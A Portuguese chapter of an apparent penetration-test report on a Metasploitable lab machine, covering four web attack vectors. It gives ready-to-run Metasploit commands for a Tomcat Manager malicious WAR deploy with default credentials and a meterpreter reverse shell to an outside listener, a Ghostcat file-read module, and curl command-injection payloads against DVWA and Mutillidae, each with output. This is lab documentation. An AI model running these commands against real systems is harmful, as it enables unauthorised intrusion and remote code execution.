[← Voltar ao Relatório Principal](../README.md)

---

# 04 — Aplicações Web

> *"Quando a aplicação web é a porta de entrada: do login ao meterpreter."*

<p>
  <img src="https://img.shields.io/badge/SEVERIDADE-CRÍTICA-red?style=for-the-badge" alt="Crítico"/>
  <img src="https://img.shields.io/badge/VETORES-4_independentes-black?style=for-the-badge" alt="4 vetores"/>
</p>

---

## Superfícies Web Exploradas

| App | Porta | Vulnerabilidade | Impacto |
|:----|:-----:|:----------------|:--------|
| Tomcat Manager | `8180` | Credenciais padrão + WAR deploy | Meterpreter como `tomcat55` |
| DVWA | `80` | Command injection | RCE como `www-data` |
| Mutillidae | `80` | Command injection (DNS lookup) | RCE como `www-data` |
| AJP/Ghostcat | `8009` | CVE-2020-1938 (file read) | Leak de `WEB-INF/web.xml` |

---

## Tomcat Manager — WAR Deploy + Meterpreter

### Acesso ao Manager

| Campo | Detalhe |
|:------|:--------|
| **URL** | `http://192.168.100.227:8180/manager/html` |
| **Credenciais** | `tomcat:tomcat` (padrão) |
| **Versão** | Apache Tomcat 5.5 |

### 📸 Painel do Manager

![Tomcat Manager](../assets/tomcat-manager.png)

### Deploy de WAR Malicioso (Meterpreter)

```bash
msfconsole -q -x "
  use exploit/multi/http/tomcat_mgr_deploy;
  set RHOSTS 192.168.100.227;
  set RPORT 8180;
  set HttpUsername tomcat;
  set HttpPassword tomcat;
  set TARGETURI /manager/html;
  set PAYLOAD java/meterpreter/reverse_tcp;
  set LHOST 10.0.0.1;
  set LPORT 4444;
  run;
"
```

### Resultado

```
[*] Uploading 0XTIMIJiHxuElUIVit.war ...
[*] Meterpreter session 1 opened (10.0.0.1:4444 -> 192.168.100.227:48496)

meterpreter > getuid
Server username: tomcat55

meterpreter > sysinfo
Computer    : metasploitable
OS          : Linux metasploitable 2.6.24-16-server (java/linux)
```

### 📸 Sessão Meterpreter

![Tomcat Meterpreter](../assets/tomcat-meterpreter.png)

> O arquivo WAR utilizado está preservado em [`assets/tomcat-reverse.war`](../assets/tomcat-reverse.war) para reprodutibilidade.

<details>
<summary>📋 <b>Logs detalhados do Tomcat Manager</b></summary>

- [`logs/tomcat_manager.html`](../logs/tomcat_manager.html) — HTML dump do Manager
- [`logs/tomcat_manager_absolute.html`](../logs/tomcat_manager_absolute.html) — Versão com paths absolutos
- [`logs/tomcat_meterpreter.txt`](../logs/tomcat_meterpreter.txt) — Log completo do Metasploit

</details>

---

## Ghostcat — AJP13 File Read (CVE-2020-1938)

### Descrição

O protocolo AJP na porta `8009` permite leitura arbitrária de arquivos dentro do diretório do webapp via o ataque **Ghostcat**.

| Campo | Detalhe |
|:------|:--------|
| **CVE** | CVE-2020-1938 |
| **Porta** | `8009/tcp` (AJP13) |
| **Módulo** | `auxiliary/admin/http/tomcat_ghostcat` |
| **Impacto** | Vazamento de `WEB-INF/web.xml` |

### Reprodução

```bash
msfconsole -q -x "
  use auxiliary/admin/http/tomcat_ghostcat;
  set RHOSTS 192.168.100.227;
  set RPORT 8009;
  run;
"
```

### Resultado (trecho)

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<web-app xmlns="http://java.sun.com/xml/ns/j2ee" version="2.4">
  <display-name>Welcome to Tomcat</display-name>
  <servlet>
    <servlet-name>org.apache.jsp.index_jsp</servlet-name>
    <servlet-class>org.apache.jsp.index_jsp</servlet-class>
  </servlet>
  <servlet-mapping>
    <servlet-name>org.apache.jsp.index_jsp</servlet-name>
    <url-pattern>/index.jsp</url-pattern>
  </servlet-mapping>
</web-app>
```

> Evidência: [`logs/ajp_ghostcat.txt`](../logs/ajp_ghostcat.txt) · [`logs/ajp_ghostcat_web.xml`](../logs/ajp_ghostcat_web.xml)

---

## DVWA — Command Injection

### Acesso

| Campo | Detalhe |
|:------|:--------|
| **URL** | `http://192.168.100.227/dvwa/` |
| **Credenciais** | `admin:password` |
| **Security Level** | Low (manipulado via cookie) |

### 📸 Dashboard DVWA

![DVWA Home](../assets/dvwa-home.png)

### Exploração — OS Command Injection

```bash
# 1. Login
curl -c cookies.txt -d "username=admin&password=password&Login=Login" \
  http://192.168.100.227/dvwa/login.php

# 2. Setar segurança para Low
curl -b cookies.txt -c cookies.txt \
  --cookie "security=low" \
  http://192.168.100.227/dvwa/security.php

# 3. Injetar comando
curl -b cookies.txt --cookie "security=low" \
  -d "ip=127.0.0.1;id;&Submit=Submit" \
  http://192.168.100.227/dvwa/vulnerabilities/exec/
```

### Resultado

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### 📸 Execução do Comando

![DVWA Command Exec](../assets/dvwa-command-exec.png)

<details>
<summary>📋 <b>Evidências detalhadas DVWA</b></summary>

- [`logs/dvwa_login.html`](../logs/dvwa_login.html) — Formulário de login
- [`logs/dvwa_login_response.html`](../logs/dvwa_login_response.html) — Resposta HTTP pós-login
- [`logs/dvwa_cookies.txt`](../logs/dvwa_cookies.txt) — Cookies capturados
- [`logs/dvwa_security_low.html`](../logs/dvwa_security_low.html) — Página de segurança
- [`logs/dvwa_command_exec.txt`](../logs/dvwa_command_exec.txt) — Output bruto
- [`logs/dvwa_exec_id.html`](../logs/dvwa_exec_id.html) — Resposta HTML da injeção

</details>

---

## Mutillidae — DNS Lookup RCE

### Descrição

O formulário de DNS Lookup do Mutillidae não sanitiza a entrada, permitindo injeção de comandos via `;`.

| Campo | Detalhe |
|:------|:--------|
| **URL** | `http://192.168.100.227/mutillidae/index.php?page=dns-lookup.php` |
| **Vulnerabilidade** | OS Command Injection |
| **Impacto** | RCE como `www-data` |

### Reprodução

```bash
curl -X POST \
  "http://192.168.100.227/mutillidae/index.php?page=dns-lookup.php" \
  -d "target_host=127.0.0.1;id;&dns-lookup-php-submit-button=Lookup+DNS"
```

### Resultado

A resposta HTML contém inline:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

> Evidência: [`logs/mutillidae_dns_lookup_rce.html`](../logs/mutillidae_dns_lookup_rce.html)

---

## Cadeia de Ataque Web

![Cadeia de Ataque Web](../assets/diagrams/04-aplicacoes-web.png)


---

[⬅️ Anterior: Credenciais](03-credenciais.md) · [➡️ Próximo: Dados Expostos](05-dados-expostos.md)
